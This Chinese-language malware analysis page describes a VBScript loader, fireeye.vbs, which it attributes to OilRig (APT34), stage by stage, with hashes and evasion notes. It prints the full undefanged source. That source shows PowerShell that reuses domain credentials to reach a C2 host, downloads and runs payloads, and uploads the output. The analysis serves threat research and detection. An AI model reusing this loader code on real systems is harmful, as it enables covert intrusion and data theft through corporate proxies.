# [sample] 伊朗 OilRig（APT34）侦察落地脚本 fireeye.vbs（UseDefaultCredentials 穿透企业代理 + googleupdate[.]download 实样）

* **攻击类型**：APT 政企内网横向落地与代理穿透下载器 · 借安全厂商文件名伪装的 VBS/PowerShell 混合后门加载脚本（复用域用户默认凭据穿透企业代理 + Base64 载荷执行回传）
* **活跃时间与地区**：2024-02-27（首次捕获/归档） · 归属伊朗情报与安全部（MOIS）关联 OilRig（APT34） · 面向高防政企及中东/跨国机构内网环境 · 原文未披露具体受害机构名称与感染总数
* **涉事软件与样本**：伪装安全厂商文件名 `fireeye.vbs`（1,883 字节）与 `fireeye.ps1` · 驻留公共目录 `%public%\Libraries\`（含子目录 `dn\` 与 `up\`） · 仿冒谷歌更新 C2 URL `hxxp://googleupdate[.]download/update-index[.]aspx?req=89330731` · 伪装 HTTP UA `Microsoft BITS/7.7` · 恶意家族 `OilRig (APT34)` · SHA-256：`704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/OilRig_(APT34)_704360d765f6_704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/OilRig_(APT34)_704360d765f6f1ef.vbs`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：借安全厂商名伪装落盘至公共库目录

* **行为序列与强迫交互**：
  1. 由前置宏文档（如招聘诱饵文档）或内网横向渗透将 1,883 字节的 VBScript 脚本命名为 `fireeye.vbs`，借知名安全厂商名（FireEye）进行文件名伪装，降低管理员人工排查时的怀疑。
  2. 脚本将工作根目录设定为系统公共隐藏常用位置 `HOME="%public%\Libraries\"`，并分别以 `dn\` 与 `up\` 作为载荷下载缓存与执行输出回传目录。
  3. 注：本脚本为落地后的无界面执行与加载脚本，不含用户可见 UI 弹窗或密码输入框（`UseDefaultCredentials` 系 .NET 网络类属性而非凭据诱导界面）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：复用域用户默认凭据透明穿透企业认证代理

* **行为序列与强迫交互**：
  1. `fireeye.vbs` 通过 `CreateObject("WScript.Shell").Run ..., 0` 隐藏拉起两段内联 PowerShell 指令（`Dwn` 与 `DownloadExecute`）。
  2. 两段 PowerShell 均实例化 `System.Net.WebClient` 并显式设置 **`$wc.UseDefaultCredentials = $true`**，配合 `User-Agent: Microsoft BITS/7.7` 与 `Accept: */*`，自动复用受害主机当前登录域账号的 Kerberos/NTLM 凭据透明穿过需要身份认证的企业上网代理。
  3. 第 1 段指令（`Dwn`）将占位符 `-_` 替换为 `dwn`，循环向仿谷歌更新域名 `hxxp://googleupdate[.]download/update-index[.]aspx?req=89330731dwn&m=d` 下载 Base64 编码的二进制载荷至 `%public%\Libraries\dn\<rand>.dwn`，在本地解码为原始字节后依据服务端返回的 `Content-Disposition` 响应头中 `filename=` 字段重命名落盘（直至抛出异常结束循环）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：后缀替换落地批处理执行并回传输出

* **行为序列与强迫交互**：
  1. 第 2 段指令（`DownloadExecute`）通过 `Replace(DownloadExecute, "-_", "bat")` 将脚本字符串中隐藏后缀的 `-_` 统一替换为 `bat`，规避直接出现 `.bat` 的静态检测。
  2. 脚本从 `hxxp://googleupdate[.]download/update-index[.]aspx?req=89330731bat&m=d` 下载 Base64 编码的命令脚本，解码写入 `%public%\Libraries\dn\<rand>.bat` 后通过 `Invoke-Expression` 执行，并将标准输出重定向至 `%public%\Libraries\up\<rand>bat`。
  3. 随后依据 `Content-Disposition` 响应头重命名为 `.bat.txt`，遍历 `%public%\Libraries\up\` 中长度大于 0 的结果文件，将文件字节流重新进行 Base64 编码覆盖写回后，调用 `$wc.UploadFile('hxxp://googleupdate[.]download/update-index[.]aspx?req=89330731upl&m=u', $_.FullName)` 回传至 C2，配合 `waitfor haha /T 3` 延迟 3 秒后删除临时输入与输出文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：并行拉起 `fireeye.ps1` 建立持久化后门通道

* **行为序列与强迫交互**：
  1. 在完成上述 HTTP 下载执行与回传任务后，`fireeye.vbs` 第 7–8 行继续隐藏调用 `powershell -ExecutionPolicy Bypass -File %public%\Libraries\fireeye.ps1`（`nWindowStyle=0`）。
  2. 借独立落地的 PowerShell 脚本 `fireeye.ps1` 建立后续情报窃取或 DNS/HTTP 持久化后门通道（注：`fireeye.ps1` 本体未包含在本单包 `.vbs` 文件内）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **完整 8 行 VBS 实样源码与静态对抗特征（实样 `704360d7...vbs`，1,883 字节）**：
```vbscript
HOME="%public%\Libraries\"
SERVER="http://googleupdate.download/update-index.aspx?req=89330731\"
Dwn="powershell ""&{$wc=(new-object System.Net.WebClient);$wc.UseDefaultCredentials=$true;$wc.Headers.add('Accept','*/*');$wc.Headers.add('User-Agent','Microsoft BITS/7.7');while(1){try{$r=Get-Random;$wc.DownloadFile('"&SERVER&"-_&m=d','"&HOME&"dn\'+$r+'.-_');Set-Content -Path ('"&HOME&"dn\'+$r+'.-_') -Value ([System.Convert]::FromBase64String((Get-Content -Path ('"&HOME&"dn\'+$r+'.-_')))) -Encoding Byte;$cd=$wc.ResponseHeaders['Content-Disposition'];Rename-Item -path ('"&HOME&"dn\'+$r+'.-_') -newname ($cd.Substring($cd.IndexOf('filename=')+9))}catch{break}}}"""
CreateObject("WScript.Shell").Run Replace(Dwn,"-_","dwn"),0
DownloadExecute="powershell ""&{$wc=(new-object System.Net.WebClient);$wc.UseDefaultCredentials=$true;$wc.Headers.add('Accept','*/*');$wc.Headers.add('User-Agent','Microsoft BITS/7.7');$r=Get-Random;$wc.DownloadFile('"&SERVER&"-_&m=d','"&HOME&"dn\'+$r+'.-_');Set-Content -Path ('"&HOME&"dn\'+$r+'.-_') -Value ([System.Convert]::FromBase64String((Get-Content -Path ('"&HOME&"dn\'+$r+'.-_')))) -Encoding Byte;Invoke-Expression ('"&HOME&"dn\'+$r+'.-_ >"&HOME&"up\'+$r+'-_');$cd=$wc.ResponseHeaders['Content-Disposition'];Rename-Item -path ('"&HOME&"up\'+$r+'-_') -newname ($cd.Substring(($cd.IndexOf('filename=')+9),($cd.Length-25))+'.bat.txt');Get-ChildItem "&HOME&"up\ | ForEach-Object {if((Get-Item ($_.FullName)).length -gt 0){[System.Convert]::ToBase64String(([System.IO.File]::ReadAllBytes($_.FullName))) | Out-File $_.FullName;$wc.UploadFile('"&SERVER&"upl&m=u',$_.FullName);waitfor haha /T 3};Remove-Item $_.FullName};Remove-Item ('"&HOME&"dn\'+$r+'.-_')}"""
CreateObject("WScript.Shell").Run Replace(DownloadExecute,"-_","bat"),0
DnsCmd="powershell -ExecutionPolicy Bypass -File "&HOME&"fireeye.ps1"
CreateObject("WScript.Shell").Run DnsCmd,0
```
* **关键规避与工程设计**：
  * **企业认证代理穿透**：`$wc.UseDefaultCredentials=$true` 结合系统合法服务标识 `Microsoft BITS/7.7`，使出站 C2 流量直接附带当前域账户认证令牌穿过需要 NTLM/Kerberos 鉴权的企业代理网关。
  * **字符串占位替换隐藏敏感扩展名**：利用 `Replace(..., "-_", "bat")` 与 `Replace(..., "-_", "dwn")` 在运行前动态还原 `.bat` 扩展名与 URL 请求参数，避免静态文本直接命中 `.bat` 与 `Invoke-Expression` 组合规则。
  * **双向 Base64 传输与自清理**：下载体经服务端 Base64 编码下发、执行输出经 `ToBase64String` 编码通过 `UploadFile` 回传，随后借助 `waitfor haha /T 3` 间隔与 `Remove-Item` 清理 `%public%\Libraries\dn\` 与 `up\` 临时痕迹。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] APT34 OilRig招聘宏文档投递SideTwist并滥用Exchange与OneDrive云盘通联.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/OilRig_(APT34)_704360d765f6_704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/OilRig_(APT34)_704360d765f6f1ef.vbs`
